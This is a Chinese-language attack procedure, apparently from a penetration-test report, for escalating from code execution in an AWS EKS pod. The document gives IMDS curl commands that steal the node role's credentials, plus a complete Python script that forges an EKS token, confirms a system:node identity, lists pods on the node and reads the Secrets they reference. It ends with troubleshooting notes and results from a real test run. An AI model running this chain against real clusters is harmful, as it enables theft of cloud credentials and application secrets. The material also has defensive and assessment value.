# EKS 节点实例角色被 aws-auth 映射为 system:node → 可读本节点 Pod 及其引用的 Secret

## 前置条件（缺一不成立）
1. 已在 EKS worker 节点上的某个 Pod 内取得命令执行；该 Pod 用的是**节点实例角色**（未启用 IRSA / 未挂独立 ServiceAccount 角色），且能访问 IMDS `169.254.169.254`。
2. 节点实例角色的策略里含 `eks:DescribeCluster`（eksctl 建节点组时默认给 `AmazonEKSWorkerNodePolicy` 就带）。
3. 集群 API 为 `endpointPrivateAccess=true`（公网不可达），但请求源在该 VPC/节点网络内（Pod 内直连，或经同集群网关 Pod 的出站通道转发）。
4. 执行机有 boto3（只用到 sts/eks），能对 `sts:GetCallerIdentity` 预签名。

## 步骤

### 0) Pod 内取节点实例角色临时凭据（IMDSv2）
```bash
TOKEN=$(curl -sX PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/ | tr -d '\r\n')
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE
# 回 AccessKeyId/SecretAccessKey/Token/Expiration；Expiration 一般 15~60 分钟
```
无 curl 时用 bash `/dev/tcp/169.254.169.254/80` 发原始 HTTP，或 python `urllib`（见脚本 `imds_creds()`）。

### 1) 用该角色 DescribeCluster，拿仅内网可达的 endpoint
```python
boto3.Session(aws_access_key_id=AK, aws_secret_access_key=SK,
              aws_session_token=ST, region_name="<region>") \
     .client("eks").describe_cluster(name="<cluster>")
```
判据：返回 `endpoint=https://<id>.gr7.<region>.eks.amazonaws.com`、`version=<x.y>`，
且 `resourcesVpcConfig.endpointPublicAccess=false`、`endpointPrivateAccess=true`。

### 2) 生成 EKS aws-iam-authenticator token
对 `sts:GetCallerIdentity` 预签名，并在签名前注入 `x-k8s-aws-id: <cluster>`：
```python
sts.meta.events.register("before-sign.sts.GetCallerIdentity",
                         lambda request, **kw: request.headers.add_header("x-k8s-aws-id", CLUSTER))
url = sts.generate_presigned_url("get_caller_identity", ExpiresIn=280, HttpMethod="GET")
token = "k8s-aws-v1." + base64.urlsafe_b64encode(url.encode()).decode().rstrip("=")
```
`ExpiresIn` 不能超过 900s（EKS 上限），实测 280s 可用。

### 3) 判定身份（唯一硬判据）
```
POST https://<eks-endpoint>/apis/authentication.k8s.io/v1/selfsubjectreviews
Authorization: Bearer k8s-aws-v1....
Content-Type: application/json

{"apiVersion":"authentication.k8s.io/v1","kind":"SelfSubjectReview"}
```
期望 `201`：
```json
{"status":{"userInfo":{"username":"system:node:ip-10-2-142-35.<region>.compute.internal",
 "groups":["system:nodes","system:authenticated"]}}}
```
若 username 不是 `system:node:*` → 该角色未被 aws-auth 映射为节点身份，本条不成立。

### 4) Node authorizer：枚举本节点 Pod
```
GET /api/v1/pods?fieldSelector=spec.nodeName%3D<node-name>
Authorization: Bearer k8s-aws-v1....
```
期望 `200` + PodList（items 非空）。大集群用 `limit=50` + `continue` 翻页；
`Accept: application/json;as=Table;v=v1;g=meta.k8s.io` 可减小回包。

### 5) 从 Pod spec 解析出 secret 引用，再按名读取
抽取 `spec.volumes[].secret.secretName`、`spec.volumes[].projected.sources[].secret.name`、
`spec.containers[].envFrom[].secretRef.name`、`spec.containers[].env[].valueFrom.secretKeyRef.name`、
`spec.imagePullSecrets[].name`，然后逐个：
```
GET /api/v1/namespaces/<ns>/secrets/<name>
GET /api/v1/namespaces/<ns>/configmaps/<name>
```
期望 `200` + 明文 data（base64）。未挂载 Secret 的 Pod 只能拿到 ConfigMap/SA token。

### 6) 阴性对照（证明是 Node authorizer 的按名限制， 아니라 권한全开）
```
GET /api/v1/namespaces/<ns>/secrets        -> 403 "secrets is forbidden ... No Object name found"
GET /api/v1/secrets                        -> 403 同上
GET /api/v1/nodes                          -> 403 "only its own Node object"
GET /api/v1/nodes/<自己的节点>              -> 200
```
只要 list secrets 能成功，说明实际权限远大于 Node authorizer（另有 ClusterRole），
报告应按更高权限描述，不要把本条当上限。

## 完整脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import base64, json, sys, urllib.parse, urllib.request
import boto3
from botocore.config import Config

REGION  = "ap-southeast-1"
CLUSTER = sys.argv[1] if len(sys.argv) > 1 else "<cluster-name>"
NODE    = "<node-name>"   # 例 ip-10-2-142-35.ap-southeast-1.compute.internal
NS      = "<namespace>"
SECRET  = "<secret-name>"
CFG = Config(retries={"max_attempts": 6, "mode": "standard"},
             connect_timeout=20, read_timeout=40)

def imds_creds():
    def req(path, method="GET", token=None):
        h = {"X-aws-ec2-metadata-token-ttl-seconds": "21600"} if token is None \
            else {"X-aws-ec2-metadata-token": token}
        r = urllib.request.Request("http://169.254.169.254" + path, method=method, headers=h)
        return urllib.request.urlopen(r, timeout=3).read().decode()
    tok  = req("/latest/api/token", "PUT")
    role = req("/latest/meta-data/iam/security-credentials/", token=tok).strip()
    return json.loads(req("/latest/meta-data/iam/security-credentials/" + role, token=tok))

def session_from(c):
    return boto3.Session(aws_access_key_id=c["AccessKeyId"],
                         aws_secret_access_key=c["SecretAccessKey"],
                         aws_session_token=c["SessionToken"], region_name=REGION)

def describe_cluster(sess):
    cl = sess.client("eks", config=CFG).describe_cluster(name=CLUSTER)["cluster"]
    print("[1] endpoint=", cl["endpoint"], "version=", cl["version"])
    print("    vpcConfig=", cl["resourcesVpcConfig"])
    return cl["endpoint"]

def k8s_token(sess, cluster_name):
    sts = sess.client("sts", config=CFG)
    sts.meta.events.register("before-sign.sts.GetCallerIdentity",
        lambda request, **kw: request.headers.add_header("x-k8s-aws-id", cluster_name))
    url = sts.generate_presigned_url("get_caller_identity", ExpiresIn=280, HttpMethod="GET")
    return "k8s-aws-v1." + base64.urlsafe_b64encode(url.encode()).decode().rstrip("=")

def k8s(endpoint, path, token, method="GET", body=None, timeout=40):
    data = None
    h = {"Authorization": "Bearer " + token, "Accept": "application/json"}
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    r = urllib.request.Request(endpoint + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def main():
    c = imds_creds(); print("[0] creds ok, AK=", c["AccessKeyId"][:8] + "***")
    sess = session_from(c)
    ep = describe_cluster(sess)
    tok = k8s_token(sess, CLUSTER); print("[2] token len=", len(tok))

    st, body = k8s(ep, "/apis/authentication.k8s.io/v1/selfsubjectreviews", tok, "POST",
                   {"apiVersion": "authentication.k8s.io/v1", "kind": "SelfSubjectReview"})
    print("[3] SelfSubjectReview", st, body[:600])
    if st != 201 or "system:node:" not in body:
        print("[-] 不成立"); return

    sel = urllib.parse.quote("spec.nodeName=" + NODE, safe="")
    st, body = k8s(ep, "/api/v1/pods?fieldSelector=" + sel, tok)
    print("[4] pods", st, "len", len(body))
    refs = set()
    try:
        items = json.loads(body[body.find("{"):])["items"]
    except Exception:
        items = []
    for p in items:
        m, s = p["metadata"], p.get("spec", {})
        found = []
        for v in s.get("volumes") or []:
            if "secret" in v: found.append(v["secret"].get("secretName"))
            for src in (v.get("projected") or {}).get("sources") or []:
                if "secret" in src: found.append(src["secret"].get("name"))
        for ctr in s.get("containers") or []:
            for e in ctr.get("envFrom") or []:
                if "secretRef" in e: found.append(e["secretRef"].get("name"))
            for e in ctr.get("env") or []:
                if e.get("valueFrom", {}).get("secretKeyRef"):
                    found.append(e["valueFrom"]["secretKeyRef"].get("name"))
        print("   ", m["namespace"], "/", m["name"], "->", found)
        refs.update(x for x in found if x)

    for name in sorted(refs):
        st, body = k8s(ep, "/api/v1/namespaces/%s/secrets/%s" % (NS, name), tok)
        print("[5] secret", name, st, body[:200])

    st, body = k8s(ep, "/api/v1/namespaces/%s/secrets" % NS, tok)
    print("[6] list secrets ->", st, body[:200])   # 期望 403 No Object name found
    st, body = k8s(ep, "/api/v1/nodes", tok)
    print("[6] list nodes  ->", st, body[:200])    # 期望 403 only its own Node object

if __name__ == "__main__":
    main()
```

## 失败常见原因
- 401/403 且 body 提到 `Unauthorized`：token 的 `x-k8s-aws-id` 与集群名不符，或签名时未真正注入该头（要先 `register` 再 `generate_presigned_url`），或凭据已过期。
- DescribeCluster `AccessDenied`：节点角色缺 `eks:DescribeCluster`，可改从 Pod 的 `KUBERNETES_SERVICE_HOST`、`/etc/hosts`、`aws-auth` 或环境变量里找 endpoint。
- 连接超时/无路由：endpoint 是私有的，必须从 VPC 内出站；从公网打永远不可达。
- SelfSubjectReview 201 但 username 是 IAM ARN（如 `arn:aws:iam::...:role/...`）：该角色只被 mapRoles 映射到某个 K8s RBAC 组，不是节点身份，权限要按对应 ClusterRoleBinding 重新评估。
- pods 列表 403：Node authorizer 未生效或被 RBAC 覆盖；检查 `fieldSelector` 是否指向**自己所在节点**（只能看本节点）。

## 实测产物（本轮）
- token：`k8s-aws-v1.` + base64url，长度 2425。
- SelfSubjectReview → 201，username=`system:node:ip-10-2-142-35.ap-southeast-1.compute.internal`，groups=`[system:nodes,system:authenticated]`。
- pods 列表 → 200（回包约 628KB，命令通道回显截断到 20381B），含业务 Deployment Pod。
- namespace 级 list secrets → 403 `No Object name found`；list nodes → 403 `only its own Node object`。